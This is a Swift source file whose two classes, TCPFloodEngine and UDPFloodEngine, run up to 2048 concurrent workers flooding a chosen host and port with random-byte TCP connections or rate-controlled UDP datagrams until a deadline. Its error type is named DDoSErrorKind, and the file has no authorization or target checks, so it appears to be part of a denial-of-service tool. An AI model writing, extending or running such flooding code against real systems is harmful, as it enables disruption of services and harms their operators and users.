import Foundation
import Network
import Darwin

// MARK: - POSIX helpers

private func resolveIPv4(_ host: String) -> in_addr? {
    var hints = addrinfo()
    hints.ai_family = AF_INET
    hints.ai_socktype = SOCK_STREAM
    var res: UnsafeMutablePointer<addrinfo>?
    guard getaddrinfo(host, nil, &hints, &res) == 0, let r = res else { return nil }
    defer { freeaddrinfo(r) }
    var current: UnsafeMutablePointer<addrinfo>? = r
    while let cur = current {
        if let sa = cur.pointee.ai_addr, cur.pointee.ai_family == AF_INET {
            return sa.withMemoryRebound(to: sockaddr_in.self, capacity: 1) { $0.pointee.sin_addr }
        }
        current = cur.pointee.ai_next
    }
    return nil
}

// MARK: - TCP Flood (POSIX, connect + send + linger)

final class TCPFloodEngine {
    private let lock = NSLock()
    private var activeSockets = 0
    private let queue = DispatchQueue(label: "tcpflood", attributes: .concurrent)
    private var active = false
    private var deadline = Date()
    private var host = ""
    private var port: UInt16 = 80
    private var payloadSize = 64
    private var onRecord: ((Bool, Int, Int, DDoSErrorKind?) -> Void)?

    var activeCount: Int { lock.lock(); let c = activeSockets; lock.unlock(); return c }

    func start(host: String, port: UInt16, concurrency: Int,
               payloadSize: Int, deadline: Date,
               logRing: LogRing?, latency: LatencyWindow?,
               onRecord: ((Bool, Int, Int, DDoSErrorKind?) -> Void)?) {
        self.host = host
        self.port = port
        self.payloadSize = Swift.max(1, payloadSize)
        self.deadline = deadline
        self.onRecord = onRecord
        self.active = true
        let n = Swift.max(1, Swift.min(concurrency, 2048))
        for _ in 0..<n {
            queue.async { [weak self] in self?.loopOne() }
        }
    }

    func stop() { active = false }

    private func loopOne() {
        while active, Date() < deadline {
            let t0 = Date()
            let ok = oneShot()
            let ms = Int(Date().timeIntervalSince(t0) * 1000)
            onRecord?(ok, ok ? payloadSize : 0, ms, ok ? nil : .refused)
            if ok {
                Thread.sleep(forTimeInterval: Double.random(in: 0.001...0.01))
            } else {
                Thread.sleep(forTimeInterval: Double.random(in: 0.05...0.2))
            }
        }
    }

    private func oneShot() -> Bool {
        guard let addr = resolveIPv4(host) else { return false }
        let fd = socket(AF_INET, SOCK_STREAM, 0)
        guard fd >= 0 else { return false }
        defer { close(fd) }
        var sa = sockaddr_in()
        sa.sin_len = UInt8(MemoryLayout<sockaddr_in>.size)
        sa.sin_family = sa_family_t(AF_INET)
        sa.sin_port = port.bigEndian
        sa.sin_addr = addr
        let cr = withUnsafePointer(to: &sa) { ptr -> Int32 in
            ptr.withMemoryRebound(to: sockaddr.self, capacity: 1) {
                connect(fd, $0, socklen_t(MemoryLayout<sockaddr_in>.size))
            }
        }
        guard cr == 0 else { return false }
        var payload = Data(count: payloadSize)
        _ = payload.withUnsafeMutableBytes { buf in
            if let p = buf.baseAddress { arc4random_buf(p, buf.count) }
        }
        let sent = payload.withUnsafeBytes { buf -> Int in
            send(fd, buf.baseAddress, buf.count, 0)
        }
        Thread.sleep(forTimeInterval: Double.random(in: 0.1...1.0))
        return sent == payloadSize
    }
}

// MARK: - UDP Flood (POSIX, fire-and-forget)

final class UDPFloodEngine {
    private let lock = NSLock()
    private var activeSockets = 0
    private let queue = DispatchQueue(label: "udpflood", attributes: .concurrent)
    private var active = false
    private var deadline = Date()
    private var host = ""
    private var port: UInt16 = 53
    private var payloadSize = 512
    private var pps: Double = 0
    private var onRecord: ((Bool, Int, Int, DDoSErrorKind?) -> Void)?

    var activeCount: Int { lock.lock(); let c = activeSockets; lock.unlock(); return c }

    func start(host: String, port: UInt16, concurrency: Int,
               payloadSize: Int, pps: Double, deadline: Date,
               logRing: LogRing?, latency: LatencyWindow?,
               onRecord: ((Bool, Int, Int, DDoSErrorKind?) -> Void)?) {
        self.host = host
        self.port = port
        self.payloadSize = Swift.max(1, payloadSize)
        self.pps = pps
        self.deadline = deadline
        self.onRecord = onRecord
        self.active = true
        let n = Swift.max(1, Swift.min(concurrency, 2048))
        for _ in 0..<n {
            queue.async { [weak self] in self?.loopOne() }
        }
    }

    func stop() { active = false }

    private func loopOne() {
        guard let addr = resolveIPv4(host) else { return }
        let fd = socket(AF_INET, SOCK_DGRAM, 0)
        guard fd >= 0 else { return }
        defer { close(fd) }
        var sa = sockaddr_in()
        sa.sin_len = UInt8(MemoryLayout<sockaddr_in>.size)
        sa.sin_family = sa_family_t(AF_INET)
        sa.sin_port = port.bigEndian
        sa.sin_addr = addr

        lock.lock(); activeSockets += 1; let myActive = activeSockets; lock.unlock()
        let perSocketPPS = pps > 0 ? pps / Double(Swift.max(1, myActive)) : 0
        let interval: TimeInterval = perSocketPPS > 0 ? 1.0 / perSocketPPS : 0

        var payload = Data(count: payloadSize)
        while active, Date() < deadline {
            _ = payload.withUnsafeMutableBytes { buf in
                if let p = buf.baseAddress { arc4random_buf(p, buf.count) }
            }
            let t0 = Date()
            let sent = withUnsafePointer(to: &sa) { saPtr -> Int in
                saPtr.withMemoryRebound(to: sockaddr.self, capacity: 1) { sa2 -> Int in
                    payload.withUnsafeBytes { buf in
                        sendto(fd, buf.baseAddress, buf.count, 0, sa2,
                               socklen_t(MemoryLayout<sockaddr_in>.size))
                    }
                }
            }
            let ms = Int(Date().timeIntervalSince(t0) * 1000)
            onRecord?(sent >= 0, sent >= 0 ? payload.count : 0, ms, sent >= 0 ? nil : .other)
            if interval > 0 { Thread.sleep(forTimeInterval: interval) }
        }
        lock.lock(); activeSockets = Swift.max(0, activeSockets - 1); lock.unlock()
    }
}
